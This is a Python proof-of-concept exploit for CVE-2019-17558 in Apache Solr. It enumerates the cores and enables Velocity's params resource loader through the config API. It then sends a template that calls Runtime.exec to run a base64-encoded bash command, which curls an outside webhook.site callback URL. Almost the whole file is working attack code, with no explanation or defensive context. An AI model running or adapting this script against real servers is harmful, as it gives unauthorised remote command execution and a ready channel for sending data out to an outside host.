import base64
import requests


def solr_shell(url):

    cmd = 'curl https://webhook.site/e5ba363a-bda5-461d-ba24-514a86029a42/solr'

    while len(cmd.encode()) % 3 != 0:
        cmd += " "
    b64 = base64.b64encode(cmd.encode()).decode()
    exec_cmd = "bash -c {echo,%s}|{base64,-d}|bash" % b64

    try:
        print(f"Enumerating cores on {url}...")
        cores = requests.get(f"{url}/solr/admin/cores?indexInfo=false&wt=json").json()["status"]
        core = list(cores)[0]
        print(f"Core: {core}")

        # CVE-2019-17558: habilita o params.resource.loader do VelocityResponseWriter
        requests.post(
            f"{url}/solr/{core}/config",
            json={
                "update-queryresponsewriter": {
                    "startup": "lazy",
                    "name": "velocity",
                    "class": "solr.VelocityResponseWriter",
                    "template.base.dir": "",
                    "solr.resource.loader.enabled": "true",
                    "params.resource.loader.enabled": "true",
                }
            },
        )

        payload = (
            '#set($x="") '
            '#set($rt=$x.class.forName("java.lang.Runtime")) '
            '#set($chr=$x.class.forName("java.lang.Character")) '
            '#set($str=$x.class.forName("java.lang.String")) '
            f'#set($ex=$rt.getRuntime().exec("{exec_cmd}")) '
            '$ex.waitFor() '
            '#set($out=$ex.getInputStream()) '
            '#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end'
        )

        shell_url = f"{url}/solr/{core}/select"
        print(f"Sending GET request to {shell_url}...")
        shell_response = requests.get(
            shell_url,
            params={"q": "1", "wt": "velocity", "v.template": "custom", "v.template.custom": payload},
        )
        print(f"HTTP {shell_response.status_code}")
        print(shell_response.text[:800])
    except requests.exceptions.RequestException as e:
        print(f"Exception occurred: {e}")
        print(f"Failed to connect to {url}.")


#solr_shell('http://127.0.0.1:8983')
 
